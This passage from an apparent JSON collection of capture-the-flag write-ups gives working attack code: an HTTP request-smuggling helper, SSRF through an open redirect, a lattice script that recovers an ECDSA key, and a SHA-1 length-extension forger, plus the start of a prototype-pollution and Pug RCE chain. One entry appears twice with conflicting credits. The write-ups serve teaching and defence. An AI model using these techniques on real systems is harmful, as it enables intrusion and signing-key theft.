using two {{Content-Length}} headers worked cleanly, so that path was dropped in favor of the simpler one.\n\n## Technical analysis\n\n**Measuring the framing disagreement:** {{/api/echo}} reports how many body bytes the *archive* (the last hop) actually saw, which makes it a direct instrument for probing framing behavior. Sending a body of {{abcde}} with two headers, {{Content-Length: 5}} and {{Content-Length: 3}}, produced {{body_bytes: 3}} — and the *next* request on that connection came back 404, because the leftover {{de}} bytes got prepended to it as the start of a new request line. Reversing the order of the two {{Content-Length}} headers caused the response to simply hang.\n\nThis pins down the desync precisely: the **front desk cuts the request at the first {{Content-Length}}** it sees, while the **archive cuts at the last {{Content-Length}}**. Whatever bytes fall after the point the front desk stopped reading — but before the point the archive stopped reading — get silently smuggled through as the start of the *next* request on that connection.\n\n**Response queue poisoning:** because responses come back in request order on a kept-alive connection, a smuggled hidden request's response doesn't come back attached to the request that smuggled it — it surfaces attached to whatever *legitimate* request happens to be sent next. Each additional smuggle pushes the backlog one slot further out, which is exactly what the catalog's hint was warning about.\n\n## Solution\n\n### 1. Build the smuggling primitive\n\nAn outer request to {{GET /api/echo}} carries two conflicting {{Content-Length}} headers — the true length of the hidden inner request, followed by {{0}} — with the hidden request's raw bytes placed in the body:\n\n~~~python\ndef smuggle(inner):\n    return (f\"GET /api/echo HTTP/1.1\\r\\nHost: {H}\\r\\nUser-Agent: z\\r\\n\"\n            f\"Content-Length: {len(inner)}\\r\\nContent-Length: 0\\r\\n\\r\\n\").encode() + inner\n~~~\n\nThe front desk reads the first {{Content-Length}} and treats the entire {{inner}} payload as the echo request's own body (so it's let through). The archive reads the last {{Content-Length}} ({{0}}), concludes the echo request has no body, and treats {{inner}}'s bytes as a brand-new pipelined request — i.e., the hidden request lands on the backroom listener, which only trusts requests that arrive via the front desk's {{X-Desk-Origin: front}} path.\n\n### 2. Queue the sequence on one connection\n\nSince receipts (and the response backlog) are connection-scoped, everything has to be sent in order over a single persistent connection:\n\n1. {{POST /api/intake}} with body {{B}} → get back a receipt number\n2. Smuggled hidden {{open}} request ({{X-Desk-Origin: front}}) → its response (the one-time ticket) surfaces on the *next* legitimate request\n3. Smuggled hidden {{finalize}} request ({{X-Case-Token: <ticket>}}, {{X-Receipt: <number>:<sha256(B)>}})\n4. A few more plain {{echo}} calls to drain the backed-up responses\n\nEach smuggle shifts the backlog by one, so the observed response sequence was:\n\n~~~\nsmuggle-open      → {\"origin\":\"front\",\"body_bytes\":0}\nfollow1           → {\"ticket\":\"<ticket>\",\"receipt_number\":1}\nsmuggle-finalize  → {\"origin\":\"front\",\"body_bytes\":0}\nfollow2           → {\"origin\":\"front\",\"body_bytes\":0}\nfollow3           → {\"closing_statement\":\"sherlockdgdg{thr33_d3sks_0n3_str34m_71c4}\"}\n~~~\n\n{{follow1}}'s body is actually the {{open}} request's response, and {{follow3}}'s body is the {{finalize}} request's response, each delayed by one \"connection slot\" per smuggle performed before it.\n\n## Flag / proof\n\n~~~\nsherlockdgdg{thr33_d3sks_0n3_str34m_71c4}\n~~~\n\n## Lessons learned\n\n- Any chain of services that parses HTTP framing independently is a request-smuggling risk the moment their parsers disagree — duplicate {{Content-Length}} headers are just as dangerous as a {{Content-Length}}/{{Transfer-Encoding}} mismatch, and RFC 9112 says a request with conflicting {{Content-Length}} values should be rejected outright, not resolved by \"pick the first/last one.\"\n- An \"echo the body length you saw\" endpoint is a powerful oracle for fingerprinting which hop terminates a request where — build and keep such probes whenever framing is in scope.\n- On a smuggling-vulnerable connection, a response doesn't necessarily belong to the request that triggered it; treat response ordering on persistent connections as untrustworthy once any smuggling primitive is confirmed.\n- An internal-only endpoint gated purely on a header like {{X-Desk-Origin: front}} is not actually restricted to that origin if any upstream hop can be tricked into forwarding attacker bytes labeled with that header.\n- Mitigate by normalizing/rejecting ambiguous framing at the first hop (reject duplicate {{Content-Length}}, reject {{Content-Length}} + {{Transfer-Encoding}} combinations) rather than relying on every downstream service parsing identically.\n\n## References\n\n- PortSwigger's HTTP request smuggling reference (CL.CL and response queue poisoning techniques)\n- RFC 9112 on HTTP/1.1 message framing and handling of conflicting {{Content-Length}} headers"
  },
{
    "id": "the-adventure-of-the-crooked-clock-marks",
    "title": "The Adventure of the Crooked Clock-Marks",
    "cat": "web",
    "sub": "Access Control",
    "diff": "Advanced",
    "type": "Writeup",
    "origin": "Original",
    "date": "2026-12-20",
    "tags": [
      "ssrf",
      "open-redirect",
      "ecdsa",
      "nonce-leakage",
      "hidden-number-problem",
      "lattice-attack",
      "sha1-length-extension",
      "ctf"
    ],
    "desc": "An SSRF via open redirect exposes an internal signing service whose ECDSA nonces leak their top 10 bits, letting a lattice (HNP) attack recover the private key, forge an access cursor, and finish with a SHA-1 length-extension forgery.",
    "event": "Sherlock'd CTF 2026 Qualifiers",
    "credit": "dianokor",
    "creditUrl": "https://github.com/dianokor/write-up/blob/master/2026/sherlockd_quals/web-exploitation/the-adventure-of-the-crooked-clock-marks/README.md",
    "objectives": [
      "How a service that \"follows every link it's given\" can be abused with an open redirect to reach an internal-only listener (SSRF)",
      "How partial nonce leakage in ECDSA signatures becomes a Hidden Number Problem solvable with lattice reduction (LLL)",
      "How to spot and exploit a SHA-1(secret || message) construction with a classic length-extension attack"
    ],
    "prereqs": [
      "Basic familiarity with Burp Suite or a similar intercepting proxy",
      "Understanding of ECDSA signing (k, r, s, nonce) and why nonce bias is dangerous",
      "Basic lattice reduction (LLL) and a Python environment with python-flint or SageMath",
      "Understanding of Merkle-Damgard hash construction (for the SHA-1 length-extension step)"
    ],
    "refs": [
      {
        "t": "OWASP Server-Side Request Forgery reference",
        "u": "https://owasp.org/www-community/attacks/Server_Side_Request_Forgery",
        "k": "External reference"
      },
      {
        "t": "Boneh & Venkatesan, \"Hardness of Computing the Most Significant Bits of Secret Keys in Diffie-Hellman and Related Schemes\" (origin of the Hidden Number Problem)",
        "u": "https://crypto.stanford.edu/~dabo/abstracts/bisect.html",
        "k": "External reference"
      },
      {
        "t": "SHA-1 length extension attack explainer",
        "u": "https://en.wikipedia.org/wiki/Length_extension_attack",
        "k": "External reference"
      }
    ],
    "related": [
      "ssrf-open-redirect-family",
      "ecdsa-nonce-bias",
      "sha1-length-extension"
    ],
    "body": "## Challenge description\n> The Cabinet checks every citation by following it wherever it leads. Its after-hours desk has no door to the street, yet the Cabinet's own runner visits it nightly. Each docket carries 41 sealed slips, each stamped with the clerk's clock. Two of those stamps are off by a single tick.\n>\n> \"A clerk who stamps the hour on every seal, Watson, has told us far more than the hour. Find the two that lie, and his seals are ours.\"\n\nOnly a single web service is given — no files.\n\n## Initial analysis\n\nThe flavor text maps cleanly onto an SSRF setup: a \"Cabinet\" that follows every citation link to its end, and an \"after-hours desk\" with no door facing the street but which the Cabinet's own runner can still reach at night — classic internal-only listener behind a service that fetches URLs on your behalf. The \"clock stamped on every seal\" line reads like a value that leaks far more about a signature than it should.\n\n{{/api/status}} gave away almost the entire structure (excerpt):\n\n~~~json\n{\"public_port\":8080, \"after_hours_port\":9091, \"redirect_query\":\"to\",\n \"citation_preview\":\"follows HTTP redirects and returns the final URL\",\n \"citation_registration\":\"targets must begin at the public cabinet listener\",\n \"docket_signature\":{\"scheme\":\"ECDSA-SHA256\",\"curve\":\"secp256k1\",\"record_count\":41},\n \"clock_note\":\"Exactly two published 10-bit clock marks are offset by one tick; all signature bytes are intact.\",\n \"witness_seal_length_hex\":40}\n~~~\n\nOnly port 8080 is open externally. Citation targets have to start at the public listener, but the preview endpoint follows redirects, and {{/jump?to=}} is an open redirect — so it can be used to reach port 9091 after all. The \"clock\" is 10 bits, and exactly two of them are off by one, while the challenge takes pains to note the signature bytes themselves are intact. Since the only thing that \"leaks\" from a signature without touching the signature bytes is the nonce, this pointed at a partial-nonce-leak problem. The witness seal is 40 hex characters, i.e. SHA-1 — and if it's built as SHA-1(secret || message), that construction is length-extendable.\n\n## Dead ends\n\nThe first reading of \"two stamps off by a single tick\" was that two signatures shared nonces {{k}} and {{k+1}}, and could be solved as a pair of simultaneous equations. That approach didn't work. The real structure was that every signature's nonce leaked its top 10 bits, and the two \"lying\" stamps were just noise added on top of that — not a special relationship between two specific signatures. There was also a hesitation about needing to identify and discard the two bad stamps before the lattice would solve — in the end, feeding all 41 records in (without removing the two liars) still produced the correct key.\n\n## Technical analysis\n\n**SSRF via open redirect:** the preview endpoint accepts a target, requires it to begin at the public listener (port 8080), but then follows HTTP redirects to their final destination. Registering a citation that points at {{/jump?to=<internal-url>}} and then previewing it lets the preview follow the redirect straight to the after-hours desk on port 9091, which has no direct external route.\n\n**Partial nonce leak -> Hidden Number Problem:** for ECDSA, {{s = k^-1 * (h + r*d) mod n}}. Setting {{t = s^-1 * r}} and {{u = s^-1 * h}} gives {{k = t*d + u (mod n)}}. If {{clock}} represents the top bits of {{k}} (specifically {{k >> 246}}), then {{k - clock*2^246}} lies in {{[0, 2^246)}}, and subtracting a further {{2^245}} centers that residual in {{[-2^245, 2^245)}}. With 41 such equations, each with a small unknown residual, this is a textbook Hidden Number Problem solvable by lattice reduction. Even using only the ~39 honest stamps would leak roughly 390 bits against a 256-bit key — comfortably enough — but as the dead-ends section notes, all 41 worked anyway.\n\n**SHA-1 length extension:** the \"witness\" cursor returned by one endpoint is not ECDSA-signed like the others — it's a 40-hex SHA-1 seal, consistent with {{SHA-1(secret || message)}}. That construction allows appending attacker-chosen data and computing a valid seal for the extended message without knowing the secret, provided the secret's length is known (or guessable).\n\n## Solution\n\n### 1. Reach the after-hours desk via the preview's redirect-following\n\n~~~http\nPOST /api/citations {\"target\":\"http://cabinet.local:8080/jump?to=http://cabinet.local:9091/desk/current\"}\nPOST /api/preview\n~~~\n\nThe preview's {{final_url}} came back as {{http://cabinet.local:9091/desk/current}}, and its {{title}} was {{packet=<base64url JSON>}}. Decoding that gave {{folio}} ({{case-65eb0689}}), the curve, the public key, a {{cursor}}, and 41 records of {{{message, r, s, clock}}}. Each {{message}} has the form {{folio=case-65eb0689&receipt=00&action=audit}}, and each {{clock}} is a 3-hex-digit value like {{1ab}} or {{075}}. The {{cursor}} itself is three dot-separated parts, {{b64url(msg).r.s}}, with {{msg}} equal to {{folio=case-65eb0689&format=cursor&scope=ledger}} — signed with what looked like the same key, meaning recovering that key would allow forging arbitrary cursors.\n\n### 2. Recover the private key from the leaked clock bits\n\nWith {{t = s^-1*r}}, {{u = s^-1*h}}, {{clock = C}}, build 41 pairs {{(t_i, (u_i - C_i*2^246 - 2^245) mod n)}} and solve the resulting Hidden Number Problem with a lattice.\n\n{{solve.py}} first verified record 0 against the public key to settle whether the hash input was the raw decoded bytes or the base64 string itself (it was the raw decoded bytes). It then built a 43x43 lattice using a Kannan embedding and ran LLL via {{python-flint}}:\n\n~~~python\n# solve.py (simplified, top-bits model only)\nfor t, u, c in zip(T, U, C):            # T = s^-1*r, U = s^-1*h, C = clock\n    A.append(t); Bv.append((u - c * 2**246 - 2**245) % n)\nW = 2**11; K = 2**256\nM = [[0] * (m + 2) for _ in range(m + 2)]\nfor i in range(m): M[i][i] = n * W\nfor i in range(m): M[m][i] = A[i] * W; M[m + 1][i] = Bv[i] * W\nM[m][m] = 1; M[m + 1][m + 1] = K\nR = fmpz_mat(M).lll()\n# check the row whose last entry is ±K: the entry just before it (±d)\n# should match the public key's x-coordinate\n~~~\n\n{{W = 2^11}} is a weighting factor that scales the sub-{{2^245}} residual error up to roughly the same magnitude as {{d}} and {{K}}, so LLL treats them comparably. All 41 records were fed in without first discarding the two \"lying\" stamps, and the top-bits model produced a candidate {{d}} that matched the public key's x-coordinate on the first attempt. (A fallback model for \"clock is the low 10 bits\" was prepared but never needed.)\n\nWith the recovered key, every nonce could be recomputed and compared against its published {{clock}}: receipts 33 (published {{3f5}}, actual {{3f4}}) and 38 (published {{3c3}}, actual {{3c2}}) were each off by exactly one tick — these are \"the two that lie\" from the flavor text.\n\n### 3. Forge a `review`-scope cursor\n\n{{forge.py}} signs an arbitrary message with the recovered key and emits it as {{b64url(msg).r.s}}. Taking the {{ledger}} cursor's message and changing only {{scope}} to {{review}}:\n\n~~~bash\n$ python forge.py \"folio=case-65eb0689&format=cursor&scope=review\"\nGET /api/review?cursor=<forged cursor>\n{\"review\":\"accepted\",\"witness_cursor\":\"<b64url>.b2a10cb9...\"}\n~~~\n\nThe returned {{witness_cursor}}'s message was {{docket=case-65eb0689&transfer=review&scope=pending}}, but its trailing value was a 40-hex SHA-1 seal rather than an ECDSA signature — not something the recovered signing key can produce.\n\n### 4. SHA-1 length extension to mint the final witness\n\nIf the seal is {{SHA-1(secret || message)}}, its five output words are exactly the internal hash state right after the final block, which is enough to continue hashing from. {{lenext.py}} implements the standard SHA-1 compression function directly and was first self-tested against {{hashlib}} using a known key to confirm correctness:\n\n~~~python\n# lenext.py (simplified; compress() implements standard SHA-1 rounds)\ndef pad(L): return b'\\x80' + b'\\x00' * ((55 - L) % 64) + struct.pack('>Q', L * 8)\ndef ext(seal, msg, keylen, add):\n    h = list(struct.unpack('>5I', bytes.fromhex(seal)))\n    glue = pad(keylen + len(msg)); total = keylen + len(msg) + len(glue)\n    data = add + pad(total + len(add))\n    for i in range(0, len(data), 64): h = compress(h, data[i:i + 64])\n    return msg + glue + add, struct.pack('>5I', *h).hex()\n~~~\n\nUsing a secret length of 49 and an appended string of {{&scope=closing}}: the original message is 50 bytes, so with the 49-byte secret that's 99 bytes total, and the SHA-1 padding ({{glue}}) adds 29 bytes, landing exactly on a 128-byte boundary — meaning the original hash ends cleanly at a block boundary. The new message is {{50 + 29 + 14 = 93}} bytes, so only one additional compression round is needed. (The secret-length value of 49 appears in the solve notes with no explanation of how it was determined — likely guessed or brute-forced.)\n\n~~~http\nGET /api/final?cursor=<forged review cursor>&witness=<b64url(extended msg)>.<new seal>\n{\"closing_statement\":\"sherlockdgdg{w1tn3ss_c0ll1s10n_59c2}\"}\n~~~\n\nInterestingly, the extended message still contains the original {{scope=pending}} earlier in the string, yet the server accepted it anyway — suggesting it reads whichever {{scope}} appears last. From first viewing {{/api/status}} at 23:35 to the flag, the whole chain took about 8 minutes.\n\n## Flag / proof\n\n~~~\nsherlockdgdg{w1tn3ss_c0ll1s10n_59c2}\n~~~\n\n## Lessons learned\n\n- An endpoint that \"just returns the final URL\" after following redirects is an SSRF primitive the moment it can be pointed, even indirectly, at an internal-only listener; restricting only the *initial* target of a request is not the same as restricting where redirects can lead.\n- ECDSA nonces must be uniformly random across their *full* bit-length. Leaking even a small, fixed set of top (or bottom) bits per signature — as with the \"clock\" value here — turns many signatures into a Hidden Number Problem that lattice reduction solves efficiently; more signatures make the attack easier, not harder.\n- Don't assume anomalies have to be paired or specially related to each other before a lattice attack can work — noisy/incorrect leaked bits in a handful of samples do not block recovery when enough clean samples are present.\n- {{SHA-1(secret || message)}} is structurally length-extendable. Any MAC-like construction built this way should be replaced with HMAC or a construction that is not vulnerable to Merkle-Damgard length extension.\n- Validate the *entirety* of a signed or sealed message's semantic content server-side (e.g., reject messages with duplicate or conflicting fields like two {{scope=}} values) rather than trusting whichever value happens to appear last.\n\n## References\n\n- OWASP SSRF reference\n- Boneh & Venkatesan's original treatment of the Hidden Number Problem (basis for the lattice attack on biased ECDSA nonces)\n- Standard references on SHA-1 / Merkle-Damgard length-extension attacks"
  },
{
    "id": "the-adventure-of-the-crooked-clock-marks",
    "title": "The Adventure of the Crooked Clock-Marks",
    "cat": "web",
    "sub": "Access Control",
    "diff": "Advanced",
    "type": "Writeup",
    "origin": "Original",
    "date": "2026-12-20",
    "tags": [
      "ssrf",
      "open-redirect",
      "ecdsa",
      "nonce-leakage",
      "hidden-number-problem",
      "lattice-attack",
      "sha1-length-extension",
      "ctf"
    ],
    "desc": "An SSRF via open redirect exposes an internal signing service whose ECDSA nonces leak their top 10 bits, letting a lattice (HNP) attack recover the private key, forge an access cursor, and finish with a SHA-1 length-extension forgery.",
    "event": "Sherlock'd CTF 2026 Qualifiers",
    "credit": "Nazmus Sadik Nafi",
    "objectives": [
      "How a service that \"follows every link it's given\" can be abused with an open redirect to reach an internal-only listener (SSRF)",
      "How partial nonce leakage in ECDSA signatures becomes a Hidden Number Problem solvable with lattice reduction (LLL)",
      "How to spot and exploit a SHA-1(secret || message) construction with a classic length-extension attack"
    ],
    "prereqs": [
      "Basic familiarity with Burp Suite or a similar intercepting proxy",
      "Understanding of ECDSA signing (k, r, s, nonce) and why nonce bias is dangerous",
      "Basic lattice reduction (LLL) and a Python environment with python-flint or SageMath",
      "Understanding of Merkle-Damgard hash construction (for the SHA-1 length-extension step)"
    ],
    "refs": [
      {
        "t": "OWASP Server-Side Request Forgery reference",
        "u": "https://owasp.org/www-community/attacks/Server_Side_Request_Forgery",
        "k": "External reference"
      },
      {
        "t": "Boneh & Venkatesan, \"Hardness of Computing the Most Significant Bits of Secret Keys in Diffie-Hellman and Related Schemes\" (origin of the Hidden Number Problem)",
        "u": "https://crypto.stanford.edu/~dabo/abstracts/bisect.html",
        "k": "External reference"
      },
      {
        "t": "SHA-1 length extension attack explainer",
        "u": "https://en.wikipedia.org/wiki/Length_extension_attack",
        "k": "External reference"
      }
    ],
    "related": [
      "ssrf-open-redirect-family",
      "ecdsa-nonce-bias",
      "sha1-length-extension"
    ],
    "body": "## Challenge description\n\n> The Cabinet checks every citation by following it wherever it leads. Its after-hours desk has no door to the street, yet the Cabinet's own runner visits it nightly. Each docket carries 41 sealed slips, each stamped with the clerk's clock. Two of those stamps are off by a single tick.\n>\n> \"A clerk who stamps the hour on every seal, Watson, has told us far more than the hour. Find the two that lie, and his seals are ours.\"\n\nOnly a single web service is given — no files.\n\n## Initial analysis\n\nThe flavor text maps cleanly onto an SSRF setup: a \"Cabinet\" that follows every citation link to its end, and an \"after-hours desk\" with no door facing the street but which the Cabinet's own runner can still reach at night — classic internal-only listener behind a service that fetches URLs on your behalf. The \"clock stamped on every seal\" line reads like a value that leaks far more about a signature than it should.\n\n{{/api/status}} gave away almost the entire structure (excerpt):\n\n~~~json\n{\"public_port\":8080, \"after_hours_port\":9091, \"redirect_query\":\"to\",\n \"citation_preview\":\"follows HTTP redirects and returns the final URL\",\n \"citation_registration\":\"targets must begin at the public cabinet listener\",\n \"docket_signature\":{\"scheme\":\"ECDSA-SHA256\",\"curve\":\"secp256k1\",\"record_count\":41},\n \"clock_note\":\"Exactly two published 10-bit clock marks are offset by one tick; all signature bytes are intact.\",\n \"witness_seal_length_hex\":40}\n~~~\n\nOnly port 8080 is open externally. Citation targets have to start at the public listener, but the preview endpoint follows redirects, and {{/jump?to=}} is an open redirect — so it can be used to reach port 9091 after all. The \"clock\" is 10 bits, and exactly two of them are off by one, while the challenge takes pains to note the signature bytes themselves are intact. Since the only thing that \"leaks\" from a signature without touching the signature bytes is the nonce, this pointed at a partial-nonce-leak problem. The witness seal is 40 hex characters, i.e. SHA-1 — and if it's built as SHA-1(secret || message), that construction is length-extendable.\n\n## Dead ends\n\nThe first reading of \"two stamps off by a single tick\" was that two signatures shared nonces {{k}} and {{k+1}}, and could be solved as a pair of simultaneous equations. That approach didn't work. The real structure was that every signature's nonce leaked its top 10 bits, and the two \"lying\" stamps were just noise added on top of that — not a special relationship between two specific signatures. There was also a hesitation about needing to identify and discard the two bad stamps before the lattice would solve — in the end, feeding all 41 records in (without removing the two liars) still produced the correct key.\n\n## Technical analysis\n\n**SSRF via open redirect:** the preview endpoint accepts a target, requires it to begin at the public listener (port 8080), but then follows HTTP redirects to their final destination. Registering a citation that points at {{/jump?to=<internal-url>}} and then previewing it lets the preview follow the redirect straight to the after-hours desk on port 9091, which has no direct external route.\n\n**Partial nonce leak -> Hidden Number Problem:** for ECDSA, {{s = k^-1 * (h + r*d) mod n}}. Setting {{t = s^-1 * r}} and {{u = s^-1 * h}} gives {{k = t*d + u (mod n)}}. If {{clock}} represents the top bits of {{k}} (specifically {{k >> 246}}), then {{k - clock*2^246}} lies in {{[0, 2^246)}}, and subtracting a further {{2^245}} centers that residual in {{[-2^245, 2^245)}}. With 41 such equations, each with a small unknown residual, this is a textbook Hidden Number Problem solvable by lattice reduction. Even using only the ~39 honest stamps would leak roughly 390 bits against a 256-bit key — comfortably enough — but as the dead-ends section notes, all 41 worked anyway.\n\n**SHA-1 length extension:** the \"witness\" cursor returned by one endpoint is not ECDSA-signed like the others — it's a 40-hex SHA-1 seal, consistent with {{SHA-1(secret || message)}}. That construction allows appending attacker-chosen data and computing a valid seal for the extended message without knowing the secret, provided the secret's length is known (or guessable).\n\n## Solution\n\n### 1. Reach the after-hours desk via the preview's redirect-following\n\n~~~http\nPOST /api/citations {\"target\":\"http://cabinet.local:8080/jump?to=http://cabinet.local:9091/desk/current\"}\nPOST /api/preview\n~~~\n\nThe preview's {{final_url}} came back as {{http://cabinet.local:9091/desk/current}}, and its {{title}} was {{packet=<base64url JSON>}}. Decoding that gave {{folio}} ({{case-65eb0689}}), the curve, the public key, a {{cursor}}, and 41 records of {{{message, r, s, clock}}}. Each {{message}} has the form {{folio=case-65eb0689&receipt=00&action=audit}}, and each {{clock}} is a 3-hex-digit value like {{1ab}} or {{075}}. The {{cursor}} itself is three dot-separated parts, {{b64url(msg).r.s}}, with {{msg}} equal to {{folio=case-65eb0689&format=cursor&scope=ledger}} — signed with what looked like the same key, meaning recovering that key would allow forging arbitrary cursors.\n\n### 2. Recover the private key from the leaked clock bits\n\nWith {{t = s^-1*r}}, {{u = s^-1*h}}, {{clock = C}}, build 41 pairs {{(t_i, (u_i - C_i*2^246 - 2^245) mod n)}} and solve the resulting Hidden Number Problem with a lattice.\n\n{{solve.py}} first verified record 0 against the public key to settle whether the hash input was the raw decoded bytes or the base64 string itself (it was the raw decoded bytes). It then built a 43x43 lattice using a Kannan embedding and ran LLL via {{python-flint}}:\n\n~~~python\n# solve.py (simplified, top-bits model only)\nfor t, u, c in zip(T, U, C):            # T = s^-1*r, U = s^-1*h, C = clock\n    A.append(t); Bv.append((u - c * 2**246 - 2**245) % n)\nW = 2**11; K = 2**256\nM = [[0] * (m + 2) for _ in range(m + 2)]\nfor i in range(m): M[i][i] = n * W\nfor i in range(m): M[m][i] = A[i] * W; M[m + 1][i] = Bv[i] * W\nM[m][m] = 1; M[m + 1][m + 1] = K\nR = fmpz_mat(M).lll()\n# check the row whose last entry is ±K: the entry just before it (±d)\n# should match the public key's x-coordinate\n~~~\n\n{{W = 2^11}} is a weighting factor that scales the sub-{{2^245}} residual error up to roughly the same magnitude as {{d}} and {{K}}, so LLL treats them comparably. All 41 records were fed in without first discarding the two \"lying\" stamps, and the top-bits model produced a candidate {{d}} that matched the public key's x-coordinate on the first attempt. (A fallback model for \"clock is the low 10 bits\" was prepared but never needed.)\n\nWith the recovered key, every nonce could be recomputed and compared against its published {{clock}}: receipts 33 (published {{3f5}}, actual {{3f4}}) and 38 (published {{3c3}}, actual {{3c2}}) were each off by exactly one tick — these are \"the two that lie\" from the flavor text.\n\n### 3. Forge a `review`-scope cursor\n\n{{forge.py}} signs an arbitrary message with the recovered key and emits it as {{b64url(msg).r.s}}. Taking the {{ledger}} cursor's message and changing only {{scope}} to {{review}}:\n\n~~~bash\n$ python forge.py \"folio=case-65eb0689&format=cursor&scope=review\"\nGET /api/review?cursor=<forged cursor>\n{\"review\":\"accepted\",\"witness_cursor\":\"<b64url>.b2a10cb9...\"}\n~~~\n\nThe returned {{witness_cursor}}'s message was {{docket=case-65eb0689&transfer=review&scope=pending}}, but its trailing value was a 40-hex SHA-1 seal rather than an ECDSA signature — not something the recovered signing key can produce.\n\n### 4. SHA-1 length extension to mint the final witness\n\nIf the seal is {{SHA-1(secret || message)}}, its five output words are exactly the internal hash state right after the final block, which is enough to continue hashing from. {{lenext.py}} implements the standard SHA-1 compression function directly and was first self-tested against {{hashlib}} using a known key to confirm correctness:\n\n~~~python\n# lenext.py (simplified; compress() implements standard SHA-1 rounds)\ndef pad(L): return b'\\x80' + b'\\x00' * ((55 - L) % 64) + struct.pack('>Q', L * 8)\ndef ext(seal, msg, keylen, add):\n    h = list(struct.unpack('>5I', bytes.fromhex(seal)))\n    glue = pad(keylen + len(msg)); total = keylen + len(msg) + len(glue)\n    data = add + pad(total + len(add))\n    for i in range(0, len(data), 64): h = compress(h, data[i:i + 64])\n    return msg + glue + add, struct.pack('>5I', *h).hex()\n~~~\n\nUsing a secret length of 49 and an appended string of {{&scope=closing}}: the original message is 50 bytes, so with the 49-byte secret that's 99 bytes total, and the SHA-1 padding ({{glue}}) adds 29 bytes, landing exactly on a 128-byte boundary — meaning the original hash ends cleanly at a block boundary. The new message is {{50 + 29 + 14 = 93}} bytes, so only one additional compression round is needed. (The secret-length value of 49 appears in the solve notes with no explanation of how it was determined — likely guessed or brute-forced.)\n\n~~~http\nGET /api/final?cursor=<forged review cursor>&witness=<b64url(extended msg)>.<new seal>\n{\"closing_statement\":\"sherlockdgdg{w1tn3ss_c0ll1s10n_59c2}\"}\n~~~\n\nInterestingly, the extended message still contains the original {{scope=pending}} earlier in the string, yet the server accepted it anyway — suggesting it reads whichever {{scope}} appears last. From first viewing {{/api/status}} at 23:35 to the flag, the whole chain took about 8 minutes.\n\n## Flag / proof\n\n~~~\nsherlockdgdg{w1tn3ss_c0ll1s10n_59c2}\n~~~\n\n## Lessons learned\n\n- An endpoint that \"just returns the final URL\" after following redirects is an SSRF primitive the moment it can be pointed, even indirectly, at an internal-only listener; restricting only the *initial* target of a request is not the same as restricting where redirects can lead.\n- ECDSA nonces must be uniformly random across their *full* bit-length. Leaking even a small, fixed set of top (or bottom) bits per signature — as with the \"clock\" value here — turns many signatures into a Hidden Number Problem that lattice reduction solves efficiently; more signatures make the attack easier, not harder.\n- Don't assume anomalies have to be paired or specially related to each other before a lattice attack can work — noisy/incorrect leaked bits in a handful of samples do not block recovery when enough clean samples are present.\n- {{SHA-1(secret || message)}} is structurally length-extendable. Any MAC-like construction built this way should be replaced with HMAC or a construction that is not vulnerable to Merkle-Damgard length extension.\n- Validate the *entirety* of a signed or sealed message's semantic content server-side (e.g., reject messages with duplicate or conflicting fields like two {{scope=}} values) rather than trusting whichever value happens to appear last.\n\n## References\n\n- OWASP SSRF reference\n- Boneh & Venkatesan's original treatment of the Hidden Number Problem (basis for the lattice attack on biased ECDSA nonces)\n- Standard references on SHA-1 / Merkle-Damgard length-extension attacks"
  },
  {
    "id": "glimpse",
    "title": "Glimpse",
    "cat": "web",
    "sub": "Web Fundamentals",
    "diff": "Advanced",
    "type": "Writeup",
    "origin": "Original",
    "date": "2026-12-17",
    "tags": [
      "prototype-pollution",
      "xss",
      "pug-rce",
      "nodejs",
      "nitectf-2026"
    ],
    "desc": "Chained a server-side prototype pollution gadget with a client-side one to log in as a function, become curator, XSS the admin bot, and hit a Pug RCE (CVE-2021-21353) for the flag.",
    "event": "niteCTF 2026",
    "credit": "miauzxw",
    "creditUrl": "https://github.com/miauzxw/nitectf-2026/blob/main/glimpse.md",
    "objectives": [
      "How a `dot-path` merge endpoint can be abused to write properties onto inherited built-in functions (e.g. `Object.prototype.valueOf`) even when `__proto__`/`constructor`/`prototype` segments are filtered",
      "How to log in \"as\" a built-in function by giving it a password through pollution, then flip a loose `== true` admin check with `\"1\"` instead of `\"true\"`",
      "How a client-side deep-merge XSS can be weaponized through a report/bot feature to reach an admin-only endpoint",
      "How nesting `constructor.prototype` one level deep can bypass a top-level-only blocklist and land a pollution on `Object.prototype`",
      "How CVE-2021-21353 (Pug `pug_debug_line` gadget) turns a polluted `block.line` into arbitrary code executed at render time"
    ],
    "prereqs": [
      "Comfortable reading JS prototype chains and `==` vs `===` coercion rules",
      "Familiarity with basic prototype-pollution CTF patterns (e.g. justCTF 2025 \"positive players\")",
      "Can read Pug compiler internals well enough to recognize a debug-line injection gadget"
    ],
    "refs": [
      {
        "t": "CVE-2021-21353 (Pug arbitrary code execution via debug line)",
        "u": "https://github.com/advisories/GHSA-p493-635q-r6gr",
        "k": "Pug RCE gadget used for final code execution"
      }
    ],
    "related": [
      "prototype-pollution-family",
      "client-side-xss-family",
      "pug-rce-family"
    ],
    "body": "## Challenge description\n\nBlack-box challenge with a Hatsune Miku theme: register an account, pick a\n\"vibe\", and get an auto-generated aura card. Goal: get RCE and read the flag.\n\n## Initial analysis\n\nTen routes total:\n\n~~~text\n/            home, pick a vibe\n/login /register /logout\n/theme       GET, dotted keys -> your session theme  (?accent=mint, ?channel.a.b=1 ...)\n/profile/:u  renders the owner's stored aura card\n/gallery     shows the one card miku \"featured\"\n/feed        JSON manifest of the featured card + a global tick counter\n/admin       {\"error\":\"curator bot only\"}  403\n/report      {\"error\":\"curators only\"}     403\n~~~\n\nThe two 403s make the intended path obvious: become a curator, push a URL to\nthe bot via {{/report}}, and let the bot (the only caller allowed) open\n{{/admin}}. No CSP anywhere, so an {{onerror}} handler would execute freely.\n\n{{/theme}} strips any segment named {{__proto__}}, {{constructor}}, or {{prototype}}\nbefore merging the result into the session theme. The same deep-merge logic\nappears client-side in {{/js/profile.js}}:\n\n~~~js\nm:function(t,s){for(var k in s){if(['__proto__','prototype','constructor'].indexOf(k)!==-1)continue;if(s[k] instanceof Object&&k in t){Object.assign(s[k],_0x.m(t[k],s[k]))}}Object.assign(t||{},s);return t}\n~~~\n\nThat file also does:\n\n~~~js\ndocument.getElementById('badge').innerHTML = _s(_t.badgeName||'valueOf')\n~~~\n\nA fallback literally named {{valueOf}}, in a prototype-pollution challenge, read\nlike a deliberate hint.\n\n## Dead ends\n\n- Tried to pollute {{Object.prototype}} directly through {{/theme}} — any segment\n  named {{__proto__}}, {{constructor}}, or {{prototype}} gets renamed to\n  {{__unsafe$...}} server-side. Confirmed with\n  {{?constructor.prototype.json spaces=5}}: {{/feed}}'s JSON stayed flat (no\n  indentation), so the write never landed.\n- Tried writing to {{session.theme}} under ~66 different guessed key names,\n  hoping to match whatever the 